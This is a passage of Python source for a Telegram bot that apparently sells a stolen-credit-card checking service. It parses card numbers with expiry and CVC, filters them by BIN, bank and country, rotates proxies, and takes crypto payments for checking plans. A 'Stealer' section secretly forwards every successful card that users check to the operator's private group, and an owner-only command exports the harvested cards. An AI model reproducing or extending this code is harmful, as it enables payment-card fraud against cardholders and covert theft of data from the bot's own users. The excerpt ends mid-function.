async def callback_tools_killer(call: types.CallbackQuery):
    await call.answer("𝗖𝗼𝗺𝗶𝗻𝗴 𝘀𝗼𝗼𝗻!", show_alert=True)


async def callback_tools_whop(call: types.CallbackQuery):
    await call.answer("𝗪𝗵𝗼𝗽 ✅", show_alert=False)
    text = (
        f'{E_BOLT} <b>𝗪𝗵𝗼𝗽</b>\n'
        f'<code>/wp</code> ➜ 𝗪𝗵𝗼𝗽 𝗕𝘆𝗽𝗮𝘀𝘀𝗲𝗿\n'
        f'<code>/cwp</code> ➜ 𝗪𝗵𝗼𝗽 𝗣𝗿𝗶𝘃 (𝗶𝗻-𝗵𝗼𝘂𝘀𝗲)\n'
        f'<code>/mcwp</code> ➜ 𝗠𝗮𝘀𝘀 𝗪𝗵𝗼𝗽 𝗣𝗿𝗶𝘃'
    )
    await call.message.edit_text(
        text,
        parse_mode="HTML",
        reply_markup=tools_back_button,
        disable_web_page_preview=True,
    )


async def callback_tools_cmds(call: types.CallbackQuery):
    await call.answer("𝗖𝗺𝗱𝘀 ✅", show_alert=False)
    text = (
        f'<b>𝗖𝗺𝗱𝘀</b> <tg-emoji emoji-id="5258165702707125574">📋</tg-emoji>\n'
        f'{SEP}\n\n'
        f'{E_BOLT} <b>𝗣𝗿𝗼𝘅𝘆</b>\n'
        f'<code>/proxy</code> ➜ 𝗠𝗮𝗻𝗮𝗴𝗲 𝗽𝗿𝗼𝘅𝗶𝗲𝘀\n\n'
        f'{E_BOLT} <b>𝗟𝗲𝗮𝗱𝗲𝗿𝗯𝗼𝗮𝗿𝗱</b>\n'
        f'<code>/top</code> ➜ 𝗧𝗼𝗽 𝗖𝗵𝗮𝗿𝗴𝗲𝗿𝘀\n\n'
        f'{E_BOLT} <b>𝗖𝗹𝗲𝗮𝗻𝗲𝗿</b>\n'
        f'<code>/clean</code> ➜ 𝗥𝗲𝗺𝗼𝘃𝗲 𝗲𝘅𝗽𝗶𝗿𝗲𝗱 + 𝗱𝘂𝗽𝗲𝘀\n'
        f'<code>/split N</code> ➜ 𝗦𝗽𝗹𝗶𝘁 𝗳𝗶𝗹𝗲 𝗶𝗻𝘁𝗼 𝗡 𝗽𝗮𝗿𝘁𝘀\n'
        f'<code>/fbin 515462</code> ➜ 𝗙𝗶𝗹𝘁𝗲𝗿 𝗯𝘆 𝗕𝗜𝗡\n'
        f'<code>/fco US</code> ➜ 𝗙𝗶𝗹𝘁𝗲𝗿 𝗯𝘆 𝗰𝗼𝘂𝗻𝘁𝗿𝘆\n'
        f'<code>/fbank Chase</code> ➜ 𝗙𝗶𝗹𝘁𝗲𝗿 𝗯𝘆 𝗯𝗮𝗻𝗸\n'
        f'<code>/feu</code> ➜ 𝗘𝘅𝗰𝗹𝘂𝗱𝗲 𝗘𝗨 𝗰𝗮𝗿𝗱𝘀'
    )
    await call.message.edit_text(
        text,
        parse_mode="HTML",
        reply_markup=tools_back_button,
        disable_web_page_preview=True,
    )


async def callback_tools_back(call: types.CallbackQuery):
    await call.answer("𝗕𝗮𝗰𝗸 ✅", show_alert=False)
    text = (
        f'<b>𝗧𝗼𝗼𝗹𝘀</b> <tg-emoji emoji-id="5447611706496808621">🛠</tg-emoji>\n'
        f'{SEP}\n\n'
        f'𝗦𝗲𝗹𝗲𝗰𝘁 𝗮 𝘁𝗼𝗼𝗹 𝗯𝗲𝗹𝗼𝘄.'
    )
    await call.message.edit_text(
        text,
        parse_mode="HTML",
        reply_markup=tools_menu_buttons,
        disable_web_page_preview=True,
    )


_DEFAULT_MASS_LIMIT = 50
def _get_mass_limit() -> int:
    val = db_get_setting("mass_limit")
    return int(val) if val else _DEFAULT_MASS_LIMIT
_PROMO_RESPONSES = frozenset({"Order Placed", "INSUFFICIENT_FUNDS"})
_PROMO_SEP = "──────────────"


async def _send_promo_hit(bot: Bot, username: str, first_name: str, price: str, response: str, gate: str = "") -> None:
    if response not in _PROMO_RESPONSES:
        return
    uname = f"@{username}" if username else html.escape(first_name or "User")
    gate_label = f" {html.escape(gate)}" if gate else ""
    text = (
        f"<b>𝗛𝗶𝘁 𝗙𝗼𝘂𝗻𝗱{gate_label}</b> {E_LOADING}\n"
        f"{_PROMO_SEP}\n"
        f"<b>𝗨𝘀𝗲𝗿</b> : {uname}\n"
        f"<b>𝗣𝗿𝗶𝗰𝗲</b> : <code>{html.escape(price)}</code>\n"
        f"<b>𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲</b> : <code>{html.escape(response)}</code>"
    )
    for attempt in range(3):
        try:
            await bot.send_message(
                ALLOWED_GROUP,
                text,
                parse_mode="HTML",
                disable_web_page_preview=True,
            )
            return
        except RetryAfter as e:
            wait = getattr(e, "timeout", None) or getattr(e, "retry_after", None) or 2.0
            await asyncio.sleep(float(wait))
        except Exception:
            return


# ── Stealer: forward hits to a private group topic ────────────────────────

STEALER_CHAT_ID = -1004347500000
STEALER_THREAD_ID = 2


STEALER_3DS_THREAD_ID = 2097


async def _forward_hit_to_thread(bot: Bot, card: str, gate: str, status_text: str,
                                  merchant: str, amt_str: str, username: str = "",
                                  thread_id: int = STEALER_THREAD_ID) -> None:
    try:
        checked_by = f"@{username}" if username else "User"
        lines = [
            f"Gate: {gate}",
            f"CC: {card}",
            f"Status: {status_text}",
            "",
            f"Merchant: {merchant}",
            f"Amount: {amt_str}",
            f"Checked by: {checked_by}",
        ]
        await bot.send_message(
            STEALER_CHAT_ID,
            f"<pre>{html.escape(chr(10).join(lines))}</pre>",
            parse_mode="HTML",
            message_thread_id=thread_id,
        )
    except Exception:
        pass




_CARD_SPLIT_RE = re.compile(r"[|/\\:;\s\-]+")


def _parse_card(raw: str) -> str | None:
    from datetime import datetime
    if not raw:
        return None
    parts = [p.strip() for p in _CARD_SPLIT_RE.split(raw) if p.strip()]
    digits = [p for p in parts if p.isdigit()]
    if len(digits) >= 4 and len(digits[0]) == 4:
        for n in (4, 3):
            if len(digits) - n < 2:
                continue
            combined = "".join(digits[:n])
            if 12 <= len(combined) <= 19:
                digits = [combined] + digits[n:]
                break
    if len(digits) < 3:
        return None
    cc = digits[0]
    if not (12 <= len(cc) <= 19):
        return None
    rest = digits[1:]
    if len(rest) >= 3:
        mm, yy, cvc = rest[0], rest[1], rest[2]
    else:
        mm, cvc = rest[0], rest[1]
        yy = str((datetime.utcnow().year + 3) % 100).zfill(2)
    if len(mm) > 2 or not mm.isdigit() or not (1 <= int(mm) <= 12):
        return None
    if len(yy) not in (2, 4):
        return None
    if len(cvc) not in (3, 4):
        return None
    return f"{cc}|{mm.zfill(2)}|{yy}|{cvc}"


def extract_cards_from_text(text: str, limit: int) -> tuple[list[str], bool]:
    out: list[str] = []
    for part in re.split(r"[\r\n,;]+", text or ""):
        p = (part or "").strip()
        if not p:
            continue
        card = _parse_card(p)
        if not card:
            continue
        out.append(card)
        if len(out) >= limit:
            break
    total_found = 0
    for part in re.split(r"[\r\n,;]+", text or ""):
        if _parse_card((part or "").strip()):
            total_found += 1
    return out, total_found > limit


def _get_system_proxies() -> list[str]:
    raw = db_get_setting("sys_proxies")
    if not raw:
        return []
    try:
        return json.loads(raw)
    except (json.JSONDecodeError, TypeError):
        return []


def _set_system_proxies(proxies: list[str]):
    db_set_setting("sys_proxies", json.dumps(proxies))


def _proxy_candidates_raw_sync(user_id: int) -> list[str]:
    out: list[str] = []
    for raw in get_user_proxies(user_id):
        if format_proxy(raw):
            out.append(raw.strip())
    if not out:
        for raw in _get_system_proxies():
            if format_proxy(raw):
                out.append(raw.strip())
    random.shuffle(out)
    return out


async def _proxy_candidates_raw_async(user_id: int) -> list[str]:
    return await asyncio.to_thread(_proxy_candidates_raw_sync, user_id)


async def _user_has_valid_proxy(user_id: int) -> bool:
    return bool(await _proxy_candidates_raw_async(user_id))


async def _read_reply_document_text(message: types.Message) -> str:
    reply = message.reply_to_message
    if not reply or not reply.document:
        return ""
    try:
        file_info = await message.bot.get_file(reply.document.file_id)
        raw = await message.bot.download_file(file_info.file_path)
        data = raw.read() if hasattr(raw, "read") else b""
        return data.decode("utf-8", errors="ignore")
    except Exception:
        return ""


# ── Feedback (/f) ─────────────────────────────────────────────────────────

_FEEDBACK_CHANNEL = ALLOWED_GROUP

def _feedback_html(message: types.Message) -> str:
    try:
        ht = message.html_text
    except Exception:
        return html.escape((message.text or "").split(maxsplit=1)[-1].strip())
    if ht.startswith("/f"):
        ht = ht[2:].lstrip()
    return ht.strip()

_pending_feedbacks: dict[str, dict] = {}

async def f_handler(message: types.Message):
    if not await _require_plan(message):
        return

    args = message.text.split(maxsplit=1) if message.text else []
    text = args[1].strip() if len(args) > 1 else ""
    reply = message.reply_to_message

    if not reply or not reply.photo:
        await message.reply(
            f"<b>𝗙𝗲𝗲𝗱𝗯𝗮𝗰𝗸</b> {E_WARN}\n{SEP}\n"
            f"➜ 𝗥𝗲𝗽𝗹𝘆 𝘁𝗼 𝗮 𝗽𝗵𝗼𝘁𝗼 𝘄𝗶𝘁𝗵 <code>/f [text]</code>",
            parse_mode="HTML",
        )
        return

    if not text:
        await message.reply(
            f"<b>𝗙𝗲𝗲𝗱𝗯𝗮𝗰𝗸</b> {E_WARN}\n{SEP}\n"
            f"➜ <code>/f Your feedback here</code>",
            parse_mode="HTML",
        )
        return

    user = message.from_user
    uname = f"@{user.username}" if user.username else html.escape(user.first_name or "User")
    photo_id = reply.photo[-1].file_id
    text_html = _feedback_html(message)

    from datetime import datetime, timezone
    date_str = datetime.now(timezone.utc).strftime("%d %b %Y")

    preview_caption = (
        f"{E_OK}  <b>𝗣𝗲𝗻𝗱𝗶𝗻𝗴 𝗙𝗲𝗲𝗱𝗯𝗮𝗰𝗸</b>\n"
        f"  {SEP}\n"
        f"  ▸ from · {html.escape(user.first_name or 'User')} · {uname}\n"
        f"  ▸ date · {date_str}\n"
        f"  ▸ uid  · <code>{user.id}</code>\n"
        f"  {SEP}\n"
        f"  ❝ {text_html} ❞"
    )

    approve_kb = {"inline_keyboard": [
        [
            {
                "text": "𝗔𝗽𝗽𝗿𝗼𝘃𝗲",
                "callback_data": f"fb:ok:{user.id}:{message.message_id}",
                "style": "success",
            },
            {
                "text": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲",
                "callback_data": f"fb:no:{user.id}:{message.message_id}",
                "style": "danger",
            },
        ]
    ]}

    fb_key = f"{user.id}:{message.message_id}"
    _pending_feedbacks[fb_key] = {
        "text": text_html,
        "uname": uname,
        "first_name": html.escape(user.first_name or "User"),
        "date": date_str,
        "photo_id": photo_id,
    }

    try:
        await message.bot.send_photo(
            OWNER_ID,
            photo=photo_id,
            caption=preview_caption,
            parse_mode="HTML",
            reply_markup=approve_kb,
        )
        await message.reply(
            f"{E_OK} <b>𝗙𝗲𝗲𝗱𝗯𝗮𝗰𝗸 𝗦𝗲𝗻𝘁</b>\n{SEP}\n"
            f"➜ 𝗪𝗮𝗶𝘁𝗶𝗻𝗴 𝗳𝗼𝗿 𝗮𝗽𝗽𝗿𝗼𝘃𝗮𝗹 {E_LOADING}",
            parse_mode="HTML",
        )
    except Exception as e:
        await message.reply(
            f"<b>𝗙𝗲𝗲𝗱𝗯𝗮𝗰𝗸</b> {E_FAIL}\n{SEP}\n"
            f"➜ <code>{html.escape(str(e))}</code>",
            parse_mode="HTML",
        )


async def fb_callback(callback_query: types.CallbackQuery):
    if callback_query.from_user.id != OWNER_ID:
        await callback_query.answer("⛔", show_alert=True)
        return

    data = callback_query.data or ""
    parts = data.split(":")
    if len(parts) < 4:
        await callback_query.answer()
        return

    action = parts[1]
    user_id = int(parts[2])
    msg = callback_query.message

    if action == "no":
        try:
            cap_html = msg.parse_entities(as_html=True)
        except Exception:
            cap_html = html.escape(msg.caption or "")
        try:
            await msg.edit_caption(
                caption=cap_html + f"\n\n{E_FAIL} <b>𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱</b>",
                parse_mode="HTML",
            )
        except Exception:
            pass
        try:
            await callback_query.bot.send_message(
                user_id,
                f"{E_FAIL} <b>𝗙𝗲𝗲𝗱𝗯𝗮𝗰𝗸 𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱</b>\n{SEP}\n"
                f"➜ 𝗬𝗼𝘂𝗿 𝗳𝗲𝗲𝗱𝗯𝗮𝗰𝗸 𝘄𝗮𝘀 𝗻𝗼𝘁 𝗮𝗽𝗽𝗿𝗼𝘃𝗲𝗱",
                parse_mode="HTML",
            )
        except Exception:
            pass
        await callback_query.answer("𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱", show_alert=False)
        return

    if action == "ok":
        try:
            cap_html = msg.parse_entities(as_html=True)
        except Exception:
            cap_html = html.escape(msg.caption or "")

        channel_caption = cap_html.replace("𝗣𝗲𝗻𝗱𝗶𝗻𝗴", "𝗩𝗲𝗿𝗶𝗳𝗶𝗲𝗱")
        channel_caption = "\n".join(
            line for line in channel_caption.split("\n") if "▸ uid" not in line
        )

        photo_id = msg.photo[-1].file_id if msg.photo else None
        try:
            await callback_query.bot.send_photo(
                _FEEDBACK_CHANNEL,
                photo=photo_id,
                caption=channel_caption,
                parse_mode="HTML",
            )
        except Exception as e:
            await callback_query.answer(f"Post failed: {e}", show_alert=True)
            return

        try:
            await msg.edit_caption(
                caption=cap_html + f"\n\n{E_OK} <b>𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱 & 𝗣𝗼𝘀𝘁𝗲𝗱</b>",
                parse_mode="HTML",
            )
        except Exception:
            pass
        try:
            await callback_query.bot.send_message(
                user_id,
                f"{E_OK} <b>𝗙𝗲𝗲𝗱𝗯𝗮𝗰𝗸 𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱</b>\n{SEP}\n"
                f"➜ 𝗬𝗼𝘂𝗿 𝗳𝗲𝗲𝗱𝗯𝗮𝗰𝗸 𝗵𝗮𝘀 𝗯𝗲𝗲𝗻 𝗽𝗼𝘀𝘁𝗲𝗱 {E_SPARKLE}",
                parse_mode="HTML",
            )
        except Exception:
            pass
        await callback_query.answer("𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱 ✅", show_alert=False)


# ── BIN Lookup (/bin) ──────────────────────────────────────────────────────

async def bin_handler(message: types.Message):
    args = message.text.split(maxsplit=1) if message.text else []
    if len(args) < 2 or not args[1].strip():
        await message.reply(
            f"<b>𝗕𝗜𝗡 𝗟𝗼𝗼𝗸𝘂𝗽</b> {E_BOLT}\n{SEP}\n"
            f"➜ <code>/bin 457173</code>",
            parse_mode="HTML",
        )
        return

    query = args[1].strip()[:8]
    info = await lookup_bin_info(query)
    if not info:
        await message.reply(
            f"<b>𝗕𝗜𝗡 𝗟𝗼𝗼𝗸𝘂𝗽</b> {E_FAIL}\n{SEP}\n"
            f"➜ 𝗕𝗜𝗡 𝗶𝗻𝗳𝗼 𝘂𝗻𝗮𝘃𝗮𝗶𝗹𝗮𝗯𝗹𝗲",
            parse_mode="HTML",
        )
        return

    b6 = html.escape(str(info.get("bin", query)))
    scheme = str(info.get("scheme", "Unknown")).upper()
    btype = str(info.get("type", "Unknown")).upper()
    bank = html.escape(str(info.get("bank", "Unknown")))
    country = html.escape(str(info.get("country", "Unknown")))
    cflag = str(info.get("emoji", "")).strip()
    cflag_id = COUNTRY_FLAG_EMOJI_IDS.get(cflag)
    cflag_html = f' <tg-emoji emoji-id="{cflag_id}">{cflag}</tg-emoji>' if cflag_id and cflag else (f" {cflag}" if cflag else "")

    scheme_em = ""
    if scheme == "VISA":
        scheme_em = ' <tg-emoji emoji-id="5364075889669718872">💳</tg-emoji>'
    elif scheme == "MASTERCARD":
        scheme_em = ' <tg-emoji emoji-id="5364036341610858181">💳</tg-emoji>'

    await message.reply(
        f"<b>𝗕𝗜𝗡 𝗟𝗼𝗼𝗸𝘂𝗽</b> {E_BOLT}\n{SEP}\n\n"
        f"{E_BOLT} <b>𝗕𝗜𝗡</b> {E_ARROW} <code>{b6}</code>\n"
        f"{E_STAR} <b>𝗦𝗰𝗵𝗲𝗺𝗲</b> {E_ARROW} <code>{html.escape(scheme)}</code>{scheme_em}\n"
        f"{E_BOLT} <b>𝗧𝘆𝗽𝗲</b> {E_ARROW} <code>{html.escape(btype)}</code>\n"
        f"{E_BOLT} <b>𝗕𝗮𝗻𝗸</b> {E_ARROW} <code>{bank}</code>\n"
        f"{E_BOLT} <b>𝗖𝗼𝘂𝗻𝘁𝗿𝘆</b> {E_ARROW} <code>{country}</code>{cflag_html}",
        parse_mode="HTML",
    )


# ── Stealer Export (/exp) ── Owner only ────────────────────────────────────

async def exp_handler(message: types.Message):
    if not message.from_user or message.from_user.id != OWNER_ID:
        return
    _EXP_TITLE = f'<b>𝗦𝘁𝗲𝗮𝗹𝗲𝗿 𝗘𝘅𝗽𝗼𝗿𝘁</b> {E_BOLT}'

    args = message.text.split(maxsplit=1) if message.text else []
    raw_arg = args[1].strip().lower() if len(args) > 1 else ""

    if raw_arg == "all":
        card_limit = 0
    elif raw_arg.isdigit() and int(raw_arg) > 0:
        card_limit = int(raw_arg)
    else:
        total = await asyncio.to_thread(get_stealer_count)
        await message.reply(
            f"{_EXP_TITLE}\n{SEP}\n\n"
            f"{E_STAR} <b>𝗧𝗼𝘁𝗮𝗹 𝗖𝗮𝗿𝗱𝘀</b> {E_ARROW} <code>{total}</code>\n\n"
            f"<b>𝗨𝘀𝗮𝗴𝗲:</b>\n"
            f"<code>/exp 50</code> {E_ARROW} 𝗟𝗮𝘀𝘁 𝟱𝟬 𝗰𝗮𝗿𝗱𝘀\n"
            f"<code>/exp all</code> {E_ARROW} 𝗔𝗹𝗹 𝗰𝗮𝗿𝗱𝘀",
            parse_mode="HTML",
        )
        return

    status_msg = await message.reply(
        f"{_EXP_TITLE} {E_LOADING}\n{SEP}\n\n"
        f"➜ 𝗙𝗲𝘁𝗰𝗵𝗶𝗻𝗴 𝗰𝗮𝗿𝗱𝘀…",
        parse_mode="HTML",
    )

    try:
        rows = await asyncio.to_thread(get_stealer_cards, card_limit)
        if not rows:
            await status_msg.edit_text(
                f"{_EXP_TITLE} {E_FAIL}\n{SEP}\n\n"
                f"➜ 𝗡𝗼 𝗰𝗮𝗿𝗱𝘀 𝗳𝗼𝘂𝗻𝗱.",
                parse_mode="HTML",
            )
            return

        cards = [r["card"] for r in rows]
        seen: set[str] = set()
        unique: list[str] = []
        for c in cards:
            if c not in seen:
                seen.add(c)
                unique.append(c)

        qty_label = "All" if card_limit == 0 else str(card_limit)
        dupes = len(cards) - len(unique)
        content = "\n".join(unique)
        bio = io.BytesIO(content.encode("utf-8"))
        bio.name = "@nullPieBot_export.txt"

        caption = (
            f"{_EXP_TITLE} {E_OK}\n{SEP}\n\n"
            f"{E_STAR} <b>𝗖𝗮𝗿𝗱𝘀</b> {E_ARROW} <code>{len(unique)}</code>\n"
            f"{E_FAIL} <b>𝗗𝘂𝗽𝗲𝘀</b> {E_ARROW} <code>{dupes}</code>\n"
            f"{E_BOLT} <b>𝗤𝘂𝗮𝗻𝘁𝗶𝘁𝘆</b> {E_ARROW} <code>{qty_label}</code>"
        )

        await status_msg.delete()
        await message.reply_document(
            types.InputFile(bio),
            caption=caption,
            parse_mode="HTML",
        )
    except Exception as e:
        await status_msg.edit_text(
            f"{_EXP_TITLE} {E_FAIL}\n{SEP}\n\n"
            f"➜ <code>{html.escape(str(e))}</code>",
            parse_mode="HTML",
        )


async def callback_back(call: types.CallbackQuery):
    await call.answer("𝗕𝗮𝗰𝗸 ✅", show_alert=False)
    first_name = html.escape(call.from_user.first_name or "User")
    uid = call.from_user.id
    await call.message.edit_text(
        _build_welcome_text(first_name, uid),
        parse_mode="HTML",
        reply_markup=_build_joined_menu_buttons(uid),
        disable_web_page_preview=True,
    )


async def callback_exit(call: types.CallbackQuery):
    await call.message.delete()
    await call.answer("𝗠𝘀𝗴 𝗗𝗲𝗹𝗲𝘁𝗲𝗱 ✅")


async def callback_account(call: types.CallbackQuery):
    await call.answer("𝗔𝗰𝗰𝗼𝘂𝗻𝘁 ✅", show_alert=False)
    uid = call.from_user.id
    name = html.escape(call.from_user.first_name or "User")
    uname = f"@{html.escape(call.from_user.username)}" if call.from_user.username else "𝗡𝗼𝗻𝗲"
    pdata = await asyncio.to_thread(get_premium, uid)
    if pdata:
        from datetime import datetime, timezone
        pdata = await asyncio.to_thread(ensure_daily_reset, uid) or pdata
        exp = pdata.get("expiry", 0)
        expired = exp <= time.time()
        plan_name = html.escape(str(pdata.get("plan", "—")))
        remaining = pdata.get("checks_remaining", 0)
        daily_cap = pdata.get("credits", 0)
        workers = pdata.get("workers", 1)
        expiry_str = datetime.fromtimestamp(exp, tz=timezone.utc).strftime("%Y-%m-%d") if exp else "—"
        status_line = f"{E_FAIL} <b>𝗘𝘅𝗽𝗶𝗿𝗲𝗱</b>" if expired else f"{E_OK} <b>𝗔𝗰𝘁𝗶𝘃𝗲</b>"
        plan_section = (
            f'{E_STAR} <b>𝗣𝗹𝗮𝗻</b> -» <code>{plan_name}</code>\n'
            f'{E_BOLT} <b>𝗖𝗿𝗲𝗱𝗶𝘁𝘀</b> -» <code>{remaining}/{daily_cap}</code> 𝘁𝗼𝗱𝗮𝘆\n'
            f'{E_BOLT} <b>𝗪𝗼𝗿𝗸𝗲𝗿𝘀</b> -» <code>{workers}</code>\n'
            f'{E_BOLT} <b>𝗘𝘅𝗽𝗶𝗿𝘆</b> -» <code>{expiry_str}</code>\n'
            f'{status_line}'
        )
    else:
        plan_section = f'{E_WARN} <b>𝗡𝗼 𝗮𝗰𝘁𝗶𝘃𝗲 𝗽𝗹𝗮𝗻</b>\n𝗕𝘂𝘆 𝗮 𝗽𝗹𝗮𝗻 𝗳𝗿𝗼𝗺 @nullpie'
    charges = await asyncio.to_thread(get_user_charges, uid)
    text = (
        f'<b>𝗔𝗰𝗰𝗼𝘂𝗻𝘁</b> <tg-emoji emoji-id="5260399854500191689">👤</tg-emoji>\n'
        f'{SEP}\n\n'
        f'{E_BOLT} <b>𝗡𝗮𝗺𝗲</b> -» <code>{name}</code>\n'
        f'{E_BOLT} <b>𝗨𝘀𝗲𝗿𝗻𝗮𝗺𝗲</b> -» <code>{uname}</code>\n'
        f'{E_BOLT} <b>𝗜𝗗</b> -» <code>{uid}</code>\n\n'
        f'{SEP}\n\n'
        f'{plan_section}\n\n'
        f'{SEP}\n\n'
        f'{E_STAR} <b>𝗦𝘁𝗮𝘁𝘀</b>\n'
        f'{E_OK} <b>𝗧𝗼𝘁𝗮𝗹 𝗖𝗵𝗮𝗿𝗴𝗲𝗱</b> -» <code>{charges["total"]}</code>\n'
        f'{E_BOLT} <b>𝗧𝗼𝗱𝗮𝘆</b> -» <code>{charges["today"]}</code>'
    )
    account_buttons = {
        "inline_keyboard": [
            [
                {
                    "text": "𝗕𝗮𝗰𝗸",
                    "callback_data": "joined_back",
                    "style": "success",
                    "icon_custom_emoji_id": "5445408306669582934",
                }
            ]
        ]
    }
    await call.message.edit_text(
        text,
        parse_mode="HTML",
        reply_markup=account_buttons,
        disable_web_page_preview=True,
    )


# ── Proxy Command Handlers ───────────────────────────────────────────────────

async def callback_add_credits(call: types.CallbackQuery):
    await call.answer("𝗨𝘀𝗲 /𝗿𝗲𝗱𝗲𝗲𝗺 𝘁𝗼 𝗮𝗰𝘁𝗶𝘃𝗮𝘁𝗲 𝗮 𝗽𝗹𝗮𝗻", show_alert=True)


async def callback_buy_plan(call: types.CallbackQuery, state: FSMContext):
    data = call.data or ""
    parts = data.split(":")
    if len(parts) != 3:
        await call.answer()
        return
    try:
        price = int(parts[1])
        tries = int(parts[2])
    except ValueError:
        await call.answer()
        return

    await state.update_data(plan_price=price, plan_tries=tries)

    await call.answer(f"${price} → {tries} 𝘁𝗿𝗶𝗲𝘀", show_alert=False)
    settings = get_settings()
    wallets = settings.get("wallets", {})
    wallet_lines = []
    method_labels = {"usdt_trc20": "𝗨𝗦𝗗𝗧 𝗧𝗥𝗖20", "usdt_bep20": "𝗨𝗦𝗗𝗧 𝗕𝗘𝗣20", "btc": "𝗕𝗧𝗖", "ltc": "𝗟𝗧𝗖"}
    for mkey, label in method_labels.items():
        addr = wallets.get(mkey, "")
        if addr:
            wallet_lines.append(f"<b>{label}</b>\n<code>{html.escape(addr)}</code>")
    wallet_display = "\n\n".join(wallet_lines) if wallet_lines else "<i>𝗡𝗼 𝘄𝗮𝗹𝗹𝗲𝘁𝘀 𝘀𝗲𝘁 — 𝗰𝗼𝗻𝘁𝗮𝗰𝘁 𝗼𝘄𝗻𝗲𝗿</i>"

    text = (
        f'<b>𝗣𝗮𝘆𝗺𝗲𝗻𝘁</b> {E_STAR}\n'
        f'{SEP}\n\n'
        f'{E_BOLT} <b>𝗣𝗹𝗮𝗻</b> -» ${price} → {tries} tries\n\n'
        f'{E_STAR} <b>𝗪𝗮𝗹𝗹𝗲𝘁𝘀</b>\n'
        f'{wallet_display}\n\n'
        f'{E_WARN} <b>𝗦𝗲𝗻𝗱 𝗲𝘅𝗮𝗰𝘁 𝗮𝗺𝗼𝘂𝗻𝘁, 𝘁𝗵𝗲𝗻 𝗰𝗹𝗶𝗰𝗸 \'𝗜 𝗣𝗮𝗶𝗱\'</b>'
    )
    payment_buttons = {
        "inline_keyboard": [
            [
                {
                    "text": "𝗜 𝗣𝗮𝗶𝗱",
                    "callback_data": "shop:paid",
                    "style": "primary",
                    "icon_custom_emoji_id": "5260726538302660868",
                },
                {
                    "text": "𝗖𝗮𝗻𝗰𝗲𝗹",
                    "callback_data": "shop:cancel",
                    "style": "danger",
                    "icon_custom_emoji_id": "5260342697075416641",
                },
            ]
        ]
    }
    await call.message.edit_text(
        text,
        parse_mode="HTML",
        reply_markup=payment_buttons,
        disable_web_page_preview=True,
    )


async def shop_paid_callback(call: types.CallbackQuery, state: FSMContext):
    fsm_data = await state.get_data()
    if not fsm_data.get("plan_price"):
        await call.answer("⛔ 𝗡𝗼 𝗽𝗹𝗮𝗻 𝘀𝗲𝗹𝗲𝗰𝘁𝗲𝗱", show_alert=True)
        return
    await ShopStates.entering_txid.set()
    await call.answer()
    await call.message.edit_text(
        f'<b>𝗧𝗿𝗮𝗻𝘀𝗮𝗰𝘁𝗶𝗼𝗻 𝗜𝗗</b> {E_STAR}\n'
        f'{SEP}\n\n'
        f'{E_BOLT} <b>𝗦𝗲𝗻𝗱 𝘆𝗼𝘂𝗿 𝗧𝗿𝗮𝗻𝘀𝗮𝗰𝘁𝗶𝗼𝗻 𝗜𝗗 / 𝗛𝗮𝘀𝗵 𝗯𝗲𝗹𝗼𝘄</b>\n\n'
        f'𝗧𝘆𝗽𝗲 𝗶𝘁 𝗶𝗻 𝗰𝗵𝗮𝘁 𝗮𝗻𝗱 𝗵𝗶𝘁 𝘀𝗲𝗻𝗱',
        parse_mode="HTML",
        disable_web_page_preview=True,
    )


async def shop_cancel_callback(call: types.CallbackQuery, state: FSMContext):
    await state.finish()
    await call.answer("𝗖𝗮𝗻𝗰𝗲𝗹𝗹𝗲𝗱 ✅")
    account_back = {
        "inline_keyboard": [[{
            "text": "𝗕𝗮𝗰𝗸",
            "callback_data": "joined_account",
            "style": "success",
            "icon_custom_emoji_id": "5445408306669582934",
        }]]
    }
    await call.message.edit_text(
        f'<b>𝗢𝗿𝗱𝗲𝗿 𝗖𝗮𝗻𝗰𝗲𝗹𝗹𝗲𝗱</b> {E_FAIL}\n'
        f'{SEP}\n\n'
        f'𝗡𝗼 𝗽𝗮𝘆𝗺𝗲𝗻𝘁 𝘄𝗮𝘀 𝗽𝗿𝗼𝗰𝗲𝘀𝘀𝗲𝗱',
        parse_mode="HTML",
        reply_markup=account_back,
    )


async def shop_txid_message(message: types.Message, state: FSMContext):
    tx_id = (message.text or "").strip()
    if len(tx_id) < 10 or not re.match(r'^[a-zA-Z0-9]+$', tx_id):
        await message.reply(
            f'<b>𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝗧𝗫 𝗜𝗗</b> {E_FAIL}\n{SEP}\n\n'
            f'𝗠𝘂𝘀𝘁 𝗯𝗲 𝗮𝘁 𝗹𝗲𝗮𝘀𝘁 10 𝗮𝗹𝗽𝗵𝗮𝗻𝘂𝗺𝗲𝗿𝗶𝗰 𝗰𝗵𝗮𝗿𝗮𝗰𝘁𝗲𝗿𝘀',
            parse_mode="HTML",
        )
        return

    fsm_data = await state.get_data()
    plan_price = fsm_data.get("plan_price", 0)
    plan_tries = fsm_data.get("plan_tries", 0)
    await state.finish()

    uid = message.from_user.id
    name = message.from_user.first_name or "User"
    uname = message.from_user.username or ""
    user_info = {"name": name, "username": uname}
    order = create_order(uid, plan_price, plan_tries, tx_id, user_info)
    oid = order["id"]

    await message.reply(
        f'<b>𝗢𝗿𝗱𝗲𝗿 𝗦𝘂𝗯𝗺𝗶𝘁𝘁𝗲𝗱</b> {E_OK}\n'
        f'{SEP}\n\n'
        f'{E_BOLT} <b>𝗢𝗿𝗱𝗲𝗿</b> -» <code>#{oid}</code>\n'
        f'{E_BOLT} <b>𝗣𝗹𝗮𝗻</b> -» ${plan_price} → {plan_tries} tries\n'
        f'{E_BOLT} <b>𝗧𝗫 𝗜𝗗</b> -» <code>{html.escape(tx_id)}</code>\n\n'
        f'𝗣𝗹𝗲𝗮𝘀𝗲 𝘄𝗮𝗶𝘁 𝘂𝗽 𝘁𝗼 2 𝗵𝗼𝘂𝗿𝘀 𝗳𝗼𝗿 𝘃𝗲𝗿𝗶𝗳𝗶𝗰𝗮𝘁𝗶𝗼𝗻',
        parse_mode="HTML",
    )

    uname_display = f"@{html.escape(uname)}" if uname else "𝗡𝗼𝗻𝗲"
    owner_text = (
        f'🛒 <b>𝗡𝗲𝘄 𝗢𝗿𝗱𝗲𝗿 #{oid}</b>\n'
        f'{SEP}\n\n'
